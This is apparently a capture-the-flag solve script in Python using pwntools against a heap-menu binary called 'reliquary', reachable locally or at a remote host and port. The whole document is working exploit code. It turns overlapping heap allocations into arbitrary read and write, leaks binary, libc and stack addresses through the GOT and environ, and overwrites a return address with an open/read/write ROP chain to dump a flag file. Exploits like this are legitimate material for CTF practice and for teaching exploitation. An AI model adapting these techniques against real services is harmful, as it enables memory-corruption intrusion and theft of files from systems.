#!/usr/bin/env python3
import sys, time
from pwn import *

HOST, PORT = '20.207.193.56', 9101
HERE = __file__.rsplit('/', 1)[0].rsplit('\\\\', 1)[0] or '.'

REMOTE = '--remote' in sys.argv
LOCAL_DIRECT = '--local-direct' in sys.argv

FORCE_NAME = None
FORCE_FD = None
for a in sys.argv:
    if a.startswith('--flag-name='):
        FORCE_NAME = a.split('=', 1)[1]
    if a.startswith('--fd='):
        FORCE_FD = int(a.split('=', 1)[1])

context.binary = elf = ELF(f'{HERE}/reliquary', checksec=False)
context.log_level = 'info'


def start():
    if REMOTE:
        return remote(HOST, PORT)
    elif LOCAL_DIRECT:
        import subprocess, shutil, os
        patched = f'{HERE}/reliquary_patched'
        if not os.path.exists(patched):
            shutil.copy(f'{HERE}/reliquary', patched)
            subprocess.run(['patchelf', '--set-interpreter', f'{HERE}/ld-linux-x86-64.so.2',
                             '--set-rpath', HERE, patched], check=True)
            os.chmod(patched, 0o755)
        return process([patched], cwd=HERE)
    else:
        return process(
            [f'{HERE}/ld-linux-x86-64.so.2', '--library-path', HERE, f'{HERE}/reliquary'],
            cwd=HERE)


def run_attempt(flag_name: bytes, fd: int):
    io = start()
    MENU = b'> '
    io.recvuntil(MENU, timeout=15)

    def menu(choice):
        io.sendline(str(choice).encode())

    def forge(length, data, short=None):
        menu(1)
        io.recvuntil(b'length (max %d): ' % 0x30, timeout=15)
        io.sendline(str(length).encode())
        r = io.recvuntil((b'relic bytes: ', b'bad length\n', b'no slab\n', b'vault full\n'), timeout=15)
        if b'relic bytes' in r:
            n = short if short is not None else length
            io.send(data[:n])
            return r + io.recvuntil(MENU, timeout=15)
        return r + io.recvuntil(MENU, timeout=15)

    def inspect_raw(idx, expected_len):
        menu(2)
        io.recvuntil(b'which: ', timeout=15)
        io.sendline(str(idx).encode())
        data = io.recvn(expected_len, timeout=15)
        io.recvuntil(b'\n', timeout=15)
        io.recvuntil(MENU, timeout=15)
        return data

    def reforge_raw(idx, data, full_len):
        menu(3)
        io.recvuntil(b'which: ', timeout=15)
        io.sendline(str(idx).encode())
        r = io.recvuntil((b'new bytes: ', b'empty\n'), timeout=15)
        assert b'new bytes' in r, r
        assert len(data) == full_len
        io.send(data)
        return r + io.recvuntil(MENU, timeout=15)

    def discard(idx):
        menu(4)
        io.recvuntil(b'which: ', timeout=15)
        io.sendline(str(idx).encode())
        return io.recvuntil(MENU, timeout=15)

    forge(8, b'A' * 8)
    discard(0)
    forge(24, b'X', short=1)

    def set_fake(fake_len, fake_ptr):
        payload = p64(0) + p64(fake_len) + p64(fake_ptr)
        for attempt in range(8):
            reforge_raw(1, payload, 24)
            if inspect_raw(1, 24) == payload:
                return
            log.warning("set_fake short/garbled write (attempt %d), retrying" % (attempt + 1))
        raise RuntimeError("could not reliably set fake struct (len=%d ptr=%#x)" % (fake_len, fake_ptr))

    def arb_read(addr, n):
        set_fake(n, addr)
        return inspect_raw(0, n)

    def arb_write(addr, data):
        set_fake(len(data), addr)
        reforge_raw(0, data, len(data))

    def arb_write_verified(addr, data, tries=8):
        for attempt in range(tries):
            arb_write(addr, data)
            back = arb_read(addr, len(data))
            if back == data:
                return
            log.warning("short/garbled write at %#x (attempt %d), retrying" % (addr, attempt + 1))
        raise RuntimeError("could not reliably write %d bytes to %#x" % (len(data), addr))

    raw = inspect_raw(1, 24)
    leak_p1 = u64(raw[16:24])
    bin_base = leak_p1 - 0x4110
    log.success("binary base = %#x" % bin_base)

    GOT_READ = bin_base + 0x3fb8
    leak_read = u64(arb_read(GOT_READ, 8))
    libc_base = leak_read - 0x114760
    log.success("libc base   = %#x" % libc_base)

    ENVIRON = libc_base + 0x222200
    stack_leak = u64(arb_read(ENVIRON, 8))
    log.success("environ     = %#x" % stack_leak)

    TARGET_LIBC_OFFSET = 0x29d90
    SCAN_SIZE = 0x800
    chunk_base = stack_leak - SCAN_SIZE
    chunk = arb_read(chunk_base, SCAN_SIZE)

    retaddr_slot = None
    target_val = libc_base + TARGET_LIBC_OFFSET
    idx = chunk.rfind(p64(target_val))
    if idx != -1 and idx % 8 == 0:
        retaddr_slot = chunk_base + idx
        log.success("retaddr slot @ %#x -> libc+0x%x" % (retaddr_slot, TARGET_LIBC_OFFSET))
    else:
        for off in range(0, SCAN_SIZE, 8):
            val = u64(chunk[off:off + 8])
            if libc_base <= val < libc_base + 0x300000:
                retaddr_slot = chunk_base + off
                log.warning("fallback retaddr slot @ %#x -> libc+0x%x" % (retaddr_slot, val - libc_base))
                break
    assert retaddr_slot is not None, "could not locate the return-address stack slot"

    POOL = bin_base + 0x40e0
    SCRATCH = POOL + 40 * 48

    POP_RDI     = libc_base + 0x2a3e5
    POP_RSI     = libc_base + 0x2be51
    POP_RDX_RBX = libc_base + 0x90399
    RET_GADGET  = libc_base + 0x29cd6
    OPEN_ADDR   = libc_base + 0x114470
    READ_ADDR   = libc_base + 0x114760
    WRITE_ADDR  = libc_base + 0x114800
    EXIT_ADDR   = libc_base + 0x45580

    name_bytes = flag_name + b"\x00"
    arb_write_verified(SCRATCH, name_bytes)

    chain  = p64(RET_GADGET)
    chain += p64(POP_RDI) + p64(SCRATCH)
    chain += p64(POP_RSI) + p64(0)
    chain += p64(OPEN_ADDR)
    chain += p64(POP_RDI) + p64(fd)
    chain += p64(POP_RSI) + p64(SCRATCH)
    chain += p64(POP_RDX_RBX) + p64(0x200) + p64(0)
    chain += p64(READ_ADDR)
    chain += p64(POP_RDI) + p64(1)
    chain += p64(POP_RSI) + p64(SCRATCH)
    chain += p64(POP_RDX_RBX) + p64(0x200) + p64(0)
    chain += p64(WRITE_ADDR)
    chain += p64(EXIT_ADDR) + p64(0)

    arb_write_verified(retaddr_slot, chain)

    log.info("opening %r (fd=%d) via ROP, triggering with 'leave'..." % (flag_name, fd))
    menu(5)
    io.recvuntil(b'the doors close.\n', timeout=10)

    out = io.recvall(timeout=5)
    io.close()
    return out


if __name__ == '__main__':
    if FORCE_NAME is not None:
        attempts = [(FORCE_NAME.encode(), FORCE_FD if FORCE_FD is not None else 3)]
    elif not REMOTE:
        attempts = [(b"flag.txt", 3)]
    else:
        names = [b"flag.txt", b"/flag.txt", b"flag", b"/flag", b"./flag.txt"]
        fds = [6, 3, 4, 5]
        attempts = [(n, fd) for fd in fds for n in names]

    success = False
    for flag_name, fd in attempts:
        log.info("=== trying filename=%r fd=%d ===" % (flag_name, fd))
        try:
            out = run_attempt(flag_name, fd)
        except Exception as e:
            log.warning("attempt failed: %r" % (e,))
            continue
        printable = bytes(b for b in out if 32 <= b < 127 or b in (9, 10, 13))
        print("raw output (%d bytes): %r" % (len(out), out[:600]))
        if len(printable) >= 4:
            print(">>> looks like real output, best guess:", out.split(b'\x00')[0].decode(errors='replace'))
            success = True
            break
        else:
            print("(empty/garbage output, trying next combination...)")

    if not success:
        print("\nNone of the automatic guesses worked. Re-run with an explicit guess, e.g.:")
        print("  python3 solve.py --remote --flag-name=<name> --fd=3")
